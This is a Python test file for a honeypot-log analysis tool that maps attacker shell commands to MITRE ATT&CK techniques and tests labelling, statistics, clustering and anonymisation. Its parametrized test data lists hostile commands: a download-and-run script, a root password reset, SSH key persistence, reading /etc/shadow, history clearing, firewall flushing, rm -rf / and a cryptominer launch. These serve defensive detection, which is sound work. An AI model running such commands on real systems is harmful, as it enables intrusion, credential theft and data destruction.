import csv

import numpy as np
import pytest

from honeylab import abtest, attack, cluster, features, ingest, labeling, report, synth
from honeylab.export import FIELDS, dataset


def test_rules_reference_is_valid():
    ids = [tid for tid, _ in attack.rules()]
    assert len(ids) == len(set(ids)) >= 15
    assert not set(ids) - set(attack.techniques()), "в rules.yaml есть отозванные ID"


@pytest.mark.parametrize(("command", "expected"), [
    ("uname -a", {"T1082"}),
    ("cd /tmp; wget <URL>; chmod 777 a.sh; sh a.sh; rm -rf a.sh",
     {"T1105", "T1222.002", "T1059.004", "T1070.004"}),
    ('echo "root:x"|chpasswd|bash', {"T1098", "T1059.004"}),
    ("echo ssh-rsa <KEY> >> .ssh/authorized_keys", {"T1098.004"}),
    ("cat /etc/shadow", {"T1003.008"}),
    ("history -c", {"T1070.003"}),
    ("iptables -F", {"T1686"}),
    ("rm -rf /", {"T1070.004", "T1485"}),
    ("rm -rf /tmp/x", {"T1070.004"}),
    ("nohup ./xmrig -o stratum+tcp://<IP>:3333 &", {"T1496.001", "T1059.004"}),
    ("cd /tmp", set()), ("echo hello", set()), ("idle", set()), ("asdfgh", set()),
])
def test_rules(command, expected):
    assert attack.match_rules(command) == expected


class FakeLabeler:
    def __init__(self):
        self.seen = 0

    async def complete_json(self, system, user, schema, max_tokens):
        import json

        items = json.loads(user)
        self.seen += len(items)
        return {"labels": [{"n": i["n"], "techniques": ["T1082", "T9999"]} for i in items]}


@pytest.fixture
def filled(engine, tmp_path):
    synth.generate(tmp_path / "logs", n_sessions=400)
    ingest.ingest_dir(engine, tmp_path / "logs")
    return engine


def test_llm_labels_are_validated_and_stored(filled):
    labeler = FakeLabeler()
    first = attack.label_commands(filled, labeler)
    assert labeler.seen > 0 and first["covered_by_llm"] > 0 and first["unlabeled_unique"] == 0
    assert all(t in attack.techniques() for s in attack.session_techniques(filled).values()
               for t in s)
    seen = labeler.seen
    attack.label_commands(filled, labeler)
    assert labeler.seen == seen


def test_kappa_matches_sklearn():
    from sklearn.metrics import cohen_kappa_score

    rng = np.random.default_rng(0)
    a, b = rng.random(200) > 0.5, rng.random(200) > 0.4
    assert labeling.kappa(a.tolist(), b.tolist()) == pytest.approx(cohen_kappa_score(a, b))
    assert labeling.kappa([True] * 5, [True] * 5) is None


def test_labeling_flow(filled, tmp_path):
    attack.label_commands(filled)
    folder = tmp_path / "labeling"
    assert labeling.sample(filled, folder, 20) == 20
    with pytest.raises(SystemExit):
        labeling.sample(filled, folder, 20)
    with pytest.raises(SystemExit):
        labeling.evaluate(filled, folder)

    auto = attack.session_techniques(filled)
    for name in ("annotator_A.csv", "annotator_B.csv"):
        with (folder / name).open(encoding="utf-8-sig", newline="") as f:
            rows = list(csv.DictReader(f))
        for i, row in enumerate(rows):
            techs = set(auto[row["session_id"]])
            if name == "annotator_B.csv" and i == 0:
                techs ^= {"T1485"}
            row["techniques"] = ";".join(sorted(techs)) or "-"
        labeling._write(folder / name, rows)
    assert labeling.merge(folder) == (19, 1)
    with pytest.raises(SystemExit):
        labeling.evaluate(filled, folder)
    gold = folder / "gold.csv"
    gold.write_text(gold.read_text(encoding="utf-8-sig").replace("?", "-"), encoding="utf-8-sig")
    result = labeling.evaluate(filled, folder)
    assert result["agreement"]["exact_match"] == 0.95
    assert result["quality"]["micro"]["recall"] == 1.0


def test_ab_finds_planted_effect_only(engine, tmp_path):
    synth.generate(tmp_path / "e", n_sessions=1500, ab_effect=0.9)
    ingest.ingest_dir(engine, tmp_path / "e")
    planted = abtest.run(engine)["triggered"]["tests"]
    assert planted["n_commands"]["significant"] and planted["n_commands"]["rank_biserial"] > 0


def test_ab_subtracts_llm_wait(filled):
    df = abtest.prepare(features.load_sessions(filled))
    waited = df[df["llm_wait_s"] > 0]
    assert len(waited) and (waited["duration_net_s"] < waited["duration_s"]).all()


@pytest.mark.parametrize(("command", "probe"), [
    ("uname -a", True), ("uname -a; nproc", True), ("cat /proc/cpuinfo | grep name", True),
    ("wget <URL>", False), ("uname -a; wget <URL>", False), ("ip-tool", False), ("", False),
])
def test_is_probe(command, probe):
    assert abtest.is_probe(command) is probe


def test_holm():
    tests = {"a": {"p": 0.01}, "b": {"p": 0.04}, "c": {"p": 0.03}}
    abtest.holm(tests)
    assert [tests[k]["p_holm"] for k in "abc"] == pytest.approx([0.03, 0.06, 0.06])


def test_tfidf_clustering_is_reproducible(filled):
    df = features.load_sessions(filled)
    one, two = features.tfidf_space(df), features.tfidf_space(df)
    assert np.allclose(one, two)
    grid = cluster.kmeans_grid(one)
    choice = cluster.best(grid)
    assert choice["silhouette"] > 0.3
    assert (cluster.best(cluster.kmeans_grid(two))["labels"] == choice["labels"]).all()


def test_noise_is_penalised():
    space = np.random.default_rng(0).normal(size=(20, 2))
    space[10:] += 50
    labels = np.array([0] * 10 + [1] * 10)
    full = cluster.metrics(space, labels)
    labels[:5] = -1
    assert cluster.metrics(space, labels)["score"] < full["score"]


def test_dataset_is_anonymous(filled):
    attack.label_commands(filled)
    df = dataset(filled, "s" * 32)
    assert list(df) == list(FIELDS)
    text = df.to_csv()
    for block in ("192.0.2.", "198.51.100.", "203.0.113."):
        assert block not in text
    assert df["synthetic"].all()


def test_report_flags_synthetic(filled):
    attack.label_commands(filled)
    abtest.run(filled)
    assert "СИНТЕТИЧЕСКИЕ ДАННЫЕ" in report.render(filled)


def test_indexed_columns_fit_postgres_btree():
    from sqlalchemy import Text

    from honeylab import db

    for table in db.metadata.tables.values():
        indexed = set(table.primary_key.columns) | {c for i in table.indexes for c in i.columns}
        assert not [c for c in indexed if isinstance(c.type, Text)], table.name
